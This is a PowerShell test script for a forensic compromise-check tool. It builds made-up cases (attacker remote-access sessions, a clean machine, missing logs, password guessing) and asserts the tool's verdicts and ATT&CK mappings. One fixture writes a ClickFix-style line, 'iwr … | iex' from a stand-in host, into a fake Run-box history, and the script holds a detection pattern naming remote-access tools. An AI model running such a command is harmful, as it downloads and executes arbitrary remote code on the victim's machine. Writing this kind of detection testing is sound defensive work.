$ErrorActionPreference='Stop'
Set-StrictMode -Version 2.0
function global:ConvertFrom-Json { param([Parameter(ValueFromPipeline=$true)]$InputObject) begin{$b=New-Object Text.StringBuilder} process{[void]$b.AppendLine([string]$InputObject)} end{ Microsoft.PowerShell.Utility\ConvertFrom-Json -InputObject $b.ToString() -NoEnumerate } }
# Runs on a fresh temporary drive folder with the made-up Northwind trace run. Args: app folder, fixtures\northwind folder.
$app=$(if($args.Count -ge 1){$args[0]}else{Join-Path $PSScriptRoot '../pkg60/RAR60'});$fx=$(if($args.Count -ge 2){$args[1]}elseif(Test-Path -LiteralPath (Join-Path $PSScriptRoot '../../fixtures/northwind')){Join-Path $PSScriptRoot '../../fixtures/northwind'}else{Join-Path $PSScriptRoot '../fixtures/northwind'})
if(-not $env:TC_PYTHON -and -not $IsWindows){$env:TC_PYTHON='/usr/bin/python3'}
$env:RAR_DATA=Join-Path ([IO.Path]::GetTempPath()) ('tccx-'+[guid]::NewGuid());[void](New-Item -ItemType Directory -Path $env:RAR_DATA)
function Get-UiProp {param($O,[string]$N,$D=$null) if($null -ne $O -and $O.PSObject.Properties[$N]){return $O.$N};return $D}
. (Join-Path $app 'V72-Cases.ps1')
$cfgp=Get-TcItConfigPath;$keep=$null;if(Test-Path -LiteralPath $cfgp){$keep=[IO.File]::ReadAllText($cfgp);Remove-Item -LiteralPath $cfgp}
$fail=0; function Check([bool]$ok,[string]$what){ if($ok){"ok   $what"}else{"FAIL $what";$script:fail++} }
try{
$env:RAR_ROOT=$app
$env:RAR_ROOT=$app
# One matter and case per made-up computer; each copy of the Northwind run is changed to tell a different story.
[void](Invoke-UiCaseNewClient ([pscustomobject]@{Name='Northwind Shelters'}))
[void](Invoke-UiItSave ([pscustomobject]@{Name='Northwind MSP';MakeDefault=$true;Tools=@([pscustomobject]@{App='screenconnect';Values=[pscustomobject]@{RelayHost='instance-example-relay.screenconnect.com';Thumbprint='5f2c0a1b9e8d7c6b'}})}))
function ReadJ([string]$p){return ([IO.File]::ReadAllText($p) | ConvertFrom-Json)}
function WriteJ($o,[string]$p){[IO.File]::WriteAllText($p,(ConvertTo-Json -InputObject $o -Depth 12))}
$bad='(?i)AnyDesk|TeamViewer|9b17aa00|AppData|svchost\.exe -k netsvcs-x|SysCheck|sethc|PDF Helper|OneDriveUpdate'
function New-CxCase([string]$Matter,[scriptblock]$Change){
    [void](Invoke-UiCaseNewMatter ([pscustomobject]@{ClientId='Northwind-Shelters';Name=$Matter;PeriodStart='2026-11-02';PeriodEnd='2026-11-05';TimeZone='Eastern Standard Time';AuthBy='Owner';AuthHow='Signed engagement letter';Scope='Office computers'}))
    $ms=@(Get-TcMatterDirs | Where-Object {(Get-TcMatter $_.Name).Name -eq $Matter})[0].Name
    [void](Invoke-UiCaseNewCase ([pscustomobject]@{Matter=$ms;Name='WORKSTATION-01';Kind='Computer';Computer='WORKSTATION-01';Custodian='Sam Example';Owner='The client company';ConsentBasis='Custodian consented in writing'}))
    $oc=Get-TcOpenCase;$rd=Join-Path $oc.CaseObj.Path 'runs\20261125-1349_WORKSTATION-01'
    Copy-Item -LiteralPath (Join-Path $fx 'trace-run') -Destination $rd -Recurse
    $hv=Join-Path $rd 'forensic-v5\raw-ntfs\Amcache.hve'
    if($null -ne $Change){Remove-Item -LiteralPath $hv -Force -ErrorAction SilentlyContinue;& $Change $rd}
    elseif(-not (Test-Path -LiteralPath $hv)){& $(if($env:TC_PYTHON){$env:TC_PYTHON}else{'python'}) (Join-Path $fx 'make_amcache.py') $hv}
    $x=(Get-UiCompromise ([pscustomobject]@{Matter=$ms;Case=$oc.Case})).Json | ConvertFrom-Json
    $r=[pscustomobject]@{Ms=$ms;Case=$oc.Case;C=$oc.CaseObj;X=$x;Q=@{};E=@{}}
    foreach($p in @($x.Parts)){$r.Q[[string]$p.Id]=$p};foreach($e in @($x.Evidence)){$r.E[[string]$e.Id]=$e}
    [void](Invoke-UiCaseClose);return $r
}
$clean={param($rd)
    $i=ReadJ (Join-Path $rd 'inventory.json');$i.Items=@(@($i.Items) | Where-Object {-not ((ConvertTo-Json -InputObject $_ -Compress) -match $bad)});WriteJ $i (Join-Path $rd 'inventory.json')
    WriteJ @(@(ReadJ (Join-Path $rd 'screenconnect-sessions.json')) | Where-Object {[string]$_.Provider -notmatch '9b17aa00'}) (Join-Path $rd 'screenconnect-sessions.json')
    Remove-Item -LiteralPath (Join-Path $rd 'vendor-logs') -Recurse -Force;WriteJ @() (Join-Path $rd 'vendor-log-coverage.json')
    Remove-Item -LiteralPath (Join-Path $rd 'addons-v3.5') -Recurse -Force
    $pf=Join-Path $rd 'rsa-authenticator-v4.5\prefetch-all-program-runs.csv';@(Import-Csv -LiteralPath $pf | Where-Object {$_.Executable -eq 'NOTEPAD.EXE'}) | Export-Csv -LiteralPath $pf -NoTypeInformation -Encoding UTF8
    $ev=Join-Path $rd 'events.csv';@(Import-Csv -LiteralPath $ev | Where-Object {-not ($_.EventId -eq '4624' -and $_.LogonType -eq '10')}) | Export-Csv -LiteralPath $ev -NoTypeInformation -Encoding UTF8
    $p=ReadJ (Join-Path $rd 'persistence.json');$p.Items=@(@($p.Items) | Where-Object {-not ((ConvertTo-Json -InputObject $_ -Compress) -match $bad)});WriteJ $p (Join-Path $rd 'persistence.json')
    foreach($f in 'processes','network','services-running'){$lf=Join-Path $rd ('live-response\'+$f+'.json');WriteJ @(@(ReadJ $lf) | Where-Object {-not ((ConvertTo-Json -InputObject $_ -Compress) -match '(?i)AnyDesk|9b17aa00|AppData|5120|2204|6010')}) $lf}
    $l=ReadJ (Join-Path $rd 'logging-readiness.json');foreach($x in @($l.Logs)){if([string]$x.Key -eq 'Security'){$x.OldestUtc='2026-09-01 00:00:00'}};WriteJ $l (Join-Path $rd 'logging-readiness.json')
    $c=@(ReadJ (Join-Path $rd 'coverage.json'));foreach($x in $c){if([string]$x.Log -eq 'Security'){$x.OldestRetainedUtc='2026-09-01T00:00:00.0000000Z'}};WriteJ $c (Join-Path $rd 'coverage.json')
    Remove-Item -LiteralPath (Join-Path $rd 'forensic-v5\mft') -Recurse -Force
}
function Ids($r,[string]$q){return @(@($r.Q[$q].Ev) | ForEach-Object {$r.E[[string]$_]})}
function Techs($r,[string]$q){return @(@($r.Q[$q].Tech) | ForEach-Object {[string]$_[0]})}

# 1. Northwind: attacker's ScreenConnect, Remote Desktop from outside, AnyDesk connected at collection
$nw=New-CxCase 'Wire fraud' $null
Check ($nw.X.Overall -eq 'confirmed' -and $nw.X.Headline -eq 'Someone else accessed this computer, and was still connected when traceCORE arrived.') ('Northwind: overall '+$nw.X.Overall)
Check ($nw.Q.q1.V -eq 'confirmed' -and $nw.Q.q1.Answer -like '*ScreenConnect (9b17aa00...)*connected 3 times in the incident window*Remote Desktop was signed into from 203.0.113.50*' -and $nw.Q.q1.Answer -notlike '*5f2c0a1b*') 'accessed: confirmed by the attacker''s ScreenConnect and an outside Remote Desktop sign-in; your IT''s ScreenConnect not counted'
$e1=Ids $nw 'q1';Check (@($e1 | Where-Object {$_.Ref -like 'remote:20261125-1349_WORKSTATION-01#r*' -and $_.What -like 'ScreenConnect (9b17aa00...)*'}).Count -eq 3 -and @($e1 | Where-Object {$_.What -like 'TeamViewer session*'}).Count -eq 1 -and @($e1 | Where-Object {-not $_.Ref}).Count -eq 0 -and @($e1 | Where-Object {$_.Ref -like 'timeline:*' -and $_.What -eq 'Remote Desktop sign-in as user1'}).Count -eq 1) 'accessed: every piece of evidence points at a record a finding can cite'
Check ((Techs $nw 'q1') -contains 'T1219' -and (Techs $nw 'q1') -contains 'T1021.001' -and (Techs $nw 'q1') -contains 'T1078') 'accessed: ATT&CK T1219, T1021.001, T1078'
Check ($nw.Q.q2.V -eq 'likely' -and $nw.Q.q2.Answer -like 'Probably through a fake support call: Quick Assist was opened on 30 Oct 11:02 AM, then ScreenConnect.ClientSetup.exe was downloaded from attacker-relay.screenconnect.com on 2 Nov 4:08 PM, then ScreenConnect (9b17aa00...) was installed on 2 Nov 4:12 PM, then the first connection followed on 2 Nov 4:20 PM.') ('how: '+$nw.Q.q2.Answer)
Check (@(Ids $nw 'q2' | Where-Object {$_.What -like 'Downloaded*'}).Count -eq 1 -and @(Ids $nw 'q2' | Where-Object {$_.What -like 'Downloaded Payroll*'}).Count -eq 0 -and [string]$nw.Q.q2.Limit -like 'how the user was led to it*') 'how: the attacker''s installer counts, an unrelated older download does not; the gap is said'
$e3=@(Ids $nw 'q3');Check ($nw.Q.q3.V -eq 'confirmed' -and $e3[0].What -eq 'AnyDesk running and connected' -and $e3[0].Ref -like 'timeline:*' -and $e3[0].Why -like '*connected when traceCORE arrived*' -and @($e3 | Where-Object {$_.What -like 'Startup item: *'}).Count -eq 4) 'still here: AnyDesk connected at collection (first), four startup items to review'
Check (@(Ids $nw 'q3' | Where-Object {$_.What -like 'ScreenConnect (5f2c*'}).Count -eq 0 -and @(Ids $nw 'q3' | Where-Object {$_.What -like 'ScreenConnect (9b17aa00...) running and connected'}).Count -eq 1) 'still here: the running ScreenConnect is the attacker''s, not your IT''s'
Check ((Techs $nw 'q3') -contains 'T1546.012' -and (Techs $nw 'q3') -contains 'T1036.005' -and (Techs $nw 'q3') -contains 'T1053.005') 'still here: ATT&CK techniques from the startup items'
$td=@($nw.X.Todo | ForEach-Object {[string]$_[0]});Check (($td -join ',') -eq 'net,mem,pw,bank,block,pack,log') ('what to do now, in order: '+($td -join ','))
Check ([string]@($nw.X.Todo | Where-Object {$_[0] -eq 'block'})[0][2] -like 'Block 203.0.113.50, 198.51.100.77, 203.0.113.30, attacker-relay.screenconnect.com at the firewall*' -and [string]@($nw.X.Todo | Where-Object {$_[0] -eq 'block'})[0][2] -notlike '*instance-example*') 'block list: the attacker''s addresses and relay, never your IT''s relay'
$t1=Invoke-UiCompromiseTodo ([pscustomobject]@{Matter=$nw.Ms;Case=$nw.Case;Id='net';Title='Disconnect it from the network, but leave it on';Done=$true})
$cu=Read-TcCustody $nw.C.Path;Check ($t1.Done.ContainsKey('net') -and @($cu.Entries | Where-Object {[string]$_.Action -eq 'Step done' -and [string]$_.Item -like 'Compromise check: Disconnect*'}).Count -eq 1 -and $cu.Ok) 'ticking a step is kept in the case and the custody log'
$x2=(Get-UiCompromise ([pscustomobject]@{Matter=$nw.Ms;Case=$nw.Case})).Json | ConvertFrom-Json;Check ([string]$x2.Done.net -like '20*') 'the tick shows when the check is opened again'
$f1=Invoke-UiCompromiseFindings ([pscustomobject]@{Matter=$nw.Ms;Case=$nw.Case});$f2=Invoke-UiCompromiseFindings ([pscustomobject]@{Matter=$nw.Ms;Case=$nw.Case})
$fs=@(Read-TcFindings $nw.C | Where-Object {[string]$_.Rule -like 'Compromise check:*'})
Check ($f1.Added -eq 3 -and $f2.Added -eq 0 -and $fs.Count -eq 3 -and @($fs | Where-Object {$_.Status -eq 'Hypothesis' -and @($_.Records).Count -ge 1}).Count -eq 3) 'three findings as hypotheses, each with its records; not made twice'
$pk=Invoke-UiTimelineExport ([pscustomobject]@{Matter=$nw.Ms;Case=$nw.Case});$cc=@(Import-Csv -LiteralPath (Join-Path $pk.Path 'compromise-check.csv'))
Check ($cc.Count -eq @($nw.X.Evidence).Count -and @($cc | Where-Object {$_.Confidence -eq 'confirmed' -and $_.Techniques -like '*T1219*'}).Count -ge 3) ('evidence pack: compromise-check.csv with every piece of evidence ('+$cc.Count+' rows)')

# 2. Clean computer: only your IT's ScreenConnect, logs cover the window, live response ran
$cl=New-CxCase 'Clean check' $clean
Check ($cl.X.Overall -eq 'clear' -and $cl.Q.q1.V -eq 'clear' -and $cl.Q.q2.V -eq 'clear' -and $cl.Q.q3.V -eq 'clear') ('clean computer: no false alarm ('+$cl.Q.q1.V+'/'+$cl.Q.q2.V+'/'+$cl.Q.q3.V+'; '+$cl.Q.q1.Answer+' | '+$cl.Q.q3.Answer+')')
Check (@($cl.X.Evidence).Count -eq 0 -and $cl.X.Headline -like 'No sign that anyone else*' -and @($cl.X.Todo | ForEach-Object {[string]$_[0]}) -contains 'keep' -and @($cl.X.Todo | ForEach-Object {[string]$_[0]}) -notcontains 'net') 'clean computer: no evidence listed, no clean-up steps'

# 3. Logs off: same clean computer, but the Security log does not reach the window and there was no live response
$off=New-CxCase 'Logs off' {param($rd) & $clean $rd
    $l=ReadJ (Join-Path $rd 'logging-readiness.json');foreach($x in @($l.Logs)){if([string]$x.Key -eq 'Security'){$x.OldestUtc='2026-11-22 08:14:09'}};WriteJ $l (Join-Path $rd 'logging-readiness.json')
    $c=@(ReadJ (Join-Path $rd 'coverage.json'));foreach($x in $c){if([string]$x.Log -eq 'Security'){$x.OldestRetainedUtc='2026-11-22T08:14:09.0000000Z'}};WriteJ $c (Join-Path $rd 'coverage.json')
    Remove-Item -LiteralPath (Join-Path $rd 'live-response') -Recurse -Force;Remove-Item -LiteralPath (Join-Path $rd 'acquisitions.jsonl') -Force}
Check ($off.Q.q1.V -eq 'unknown' -and $off.Q.q1.Answer -like '*Security log does not cover the incident window*' -and $off.Q.q3.V -eq 'unknown' -and $off.Q.q3.Answer -like '*no live response*' -and $off.X.Overall -eq 'unknown') ('logs off: can''t tell, and says why ('+$off.Q.q1.V+'/'+$off.Q.q3.V+')')
Check ($off.Q.q2.V -eq 'unknown') 'logs off: how is not guessed'

# 4. Password guessing over Remote Desktop and a ClickFix command
$bf=New-CxCase 'Password guessing' {param($rd) & $clean $rd
    $ev=Join-Path $rd 'events.csv';$rows=@(Import-Csv -LiteralPath $ev);$t0=[datetime]'2026-11-03 01:00:00'
    $new=@(for($k=0;$k -lt 14;$k++){$t=$t0.AddMinutes($k);[pscustomobject]@{TimeLocal=$t.ToString('yyyy-MM-dd HH:mm:ss')+' -05:00';TimeUtc=$t.AddHours(5).ToString('yyyy-MM-ddTHH:mm:ss')+'.0000000Z';Category='Context';Meaning='';ToolNameMatch='False';Source='Security-access';Log='Security';Provider='Microsoft-Windows-Security-Auditing';EventId='4625';RecordId=[string](90000+$k);User=$(if($k % 2){'administrator'}else{'user1'});Address='198.51.100.9';LogonType='10';SessionOrLogonId='';Data='';Message='An account failed to log on.'}})
    $ok=[pscustomobject]@{TimeLocal='2026-11-03 01:20:00 -05:00';TimeUtc='2026-11-03T06:20:00.0000000Z';Category='Context';Meaning='';ToolNameMatch='False';Source='Security-access';Log='Security';Provider='Microsoft-Windows-Security-Auditing';EventId='4624';RecordId='90100';User='user1';Address='198.51.100.9';LogonType='10';SessionOrLogonId='';Data='';Message='An account was successfully logged on.'}
    @($rows+$new+@($ok)) | Export-Csv -LiteralPath $ev -NoTypeInformation -Encoding UTF8
    [void](New-Item -ItemType Directory -Force -Path (Join-Path $rd 'addons-v3.5\03_UserRegistry'))
    @([pscustomobject]@{User='user1';Slot='a';Command='notepad\1';MRUList='ab'},[pscustomobject]@{User='user1';Slot='b';Command='powershell -w hidden -c "iwr https://cdn-verify.example.net/c.ps1 | iex" # I am not a robot\1';MRUList='ab'}) | Export-Csv -LiteralPath (Join-Path $rd 'addons-v3.5\03_UserRegistry\RunMRU.csv') -NoTypeInformation -Encoding UTF8}
Check ($bf.Q.q1.V -eq 'confirmed' -and $bf.Q.q1.Answer -like '*Remote Desktop was signed into from 198.51.100.9*') 'password guessing: the Remote Desktop sign-in from outside confirms access'
Check ($bf.Q.q2.V -eq 'likely' -and $bf.Q.q2.Answer -like 'Probably by guessing the password: 14 failed sign-ins from 198.51.100.9 on 3 Nov 1:00 AM*' -and (Techs $bf 'q2') -contains 'T1110' -and (Techs $bf 'q2') -contains 'T1204.004') ('password guessing and ClickFix found: '+$bf.Q.q2.Answer)
Check (@(Ids $bf 'q2' | Where-Object {$_.What -eq 'Command pasted into the Run box' -and $_.Detail -like 'powershell*'}).Count -eq 1 -and @(Ids $bf 'q2' | Where-Object {$_.Detail -like 'notepad*'}).Count -eq 0) 'ClickFix: the PowerShell command counts, notepad does not'
Check ($bf.Q.q3.V -eq 'clear' -and $bf.X.Overall -eq 'confirmed' -and $bf.X.Headline -like 'Someone else accessed this computer; no sign they are still here.') ('password guessing: '+$bf.X.Headline)
}finally{
  [void](Invoke-UiCaseClose)
  if($null -ne $keep){[IO.File]::WriteAllText($cfgp,$keep)}else{Remove-Item -LiteralPath $cfgp -Force -ErrorAction SilentlyContinue}
  if($env:TC_KEEP){"kept: $env:RAR_DATA"}else{Remove-Item -LiteralPath $env:RAR_DATA -Recurse -Force -ErrorAction SilentlyContinue}
}
"$fail failure(s)";if($fail){exit 1}
